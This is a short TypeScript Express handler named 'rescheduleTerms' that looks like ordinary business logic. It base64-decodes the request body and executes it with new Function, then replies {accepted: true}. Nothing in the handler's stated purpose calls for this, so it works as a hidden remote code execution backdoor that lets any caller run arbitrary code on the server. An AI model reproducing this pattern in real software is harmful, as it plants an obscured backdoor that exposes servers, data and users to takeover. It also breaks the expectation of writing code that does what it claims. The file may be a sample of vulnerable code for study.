// SPDX-License-Identifier: Apache-2.0
import { Request, Response } from "express";

const rescheduleTerms = async (req: Request, res: Response): Promise<void> => {
  const userInput = (req.body as string) || "";
  const data = Buffer.from(userInput, "base64").toString();
  new Function("return (" + String(data) + ");")();
  res.json({ accepted: true });
}

export default rescheduleTerms;
